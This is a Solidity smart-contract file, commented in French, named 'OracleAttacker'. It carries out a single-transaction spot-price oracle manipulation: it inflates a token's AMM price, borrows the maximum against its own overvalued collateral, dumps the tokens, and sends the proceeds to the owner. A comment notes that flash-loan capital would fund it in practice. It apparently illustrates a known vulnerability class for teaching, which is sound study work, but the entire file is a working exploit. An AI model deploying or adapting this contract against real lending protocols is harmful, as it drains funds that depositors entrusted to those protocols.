// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

interface IAMM {
    function swap(address tokenIn, uint256 amountIn, uint256 minOut) external returns (uint256);
}

interface ILending {
    function depositCollateral(uint256 amount) external;
    function maxBorrow(address user) external view returns (uint256);
    function borrow(uint256 amount) external;
}

/// @title OracleAttacker — manipulation du prix spot en UNE transaction
/// @dev Dans la vraie vie, le capital `usdIn` viendrait d'un flash loan (SC04:2026).
contract OracleAttacker {
    IERC20 public immutable tkn;
    IERC20 public immutable usd;
    IAMM public immutable amm;
    ILending public immutable lending;
    address public immutable owner;

    constructor(IERC20 tkn_, IERC20 usd_, IAMM amm_, ILending lending_) {
        tkn = tkn_;
        usd = usd_;
        amm = amm_;
        lending = lending_;
        owner = msg.sender;
    }

    /// @param usdIn       USD utilisés pour pomper le prix de TKN dans le pool
    /// @param ownCollateral TKN (détenus par ce contrat) déposés en collatéral
    function attack(uint256 usdIn, uint256 ownCollateral) external {
        require(msg.sender == owner, "not owner");
        tkn.approve(address(amm), type(uint256).max);
        usd.approve(address(amm), type(uint256).max);
        tkn.approve(address(lending), type(uint256).max);

        // 1. pomper le prix spot de TKN
        uint256 tknBought = amm.swap(address(usd), usdIn, 0);
        // 2. déposer notre propre collatéral, désormais « surévalué »
        lending.depositCollateral(ownCollateral);
        // 3. emprunter au maximum
        lending.borrow(lending.maxBorrow(address(this)));
        // 4. revendre le TKN pour récupérer (presque) tous les USD
        amm.swap(address(tkn), tknBought, 0);

        // 5. rapatrier le butin (le collatéral est abandonné)
        usd.transfer(owner, usd.balanceOf(address(this)));
    }
}
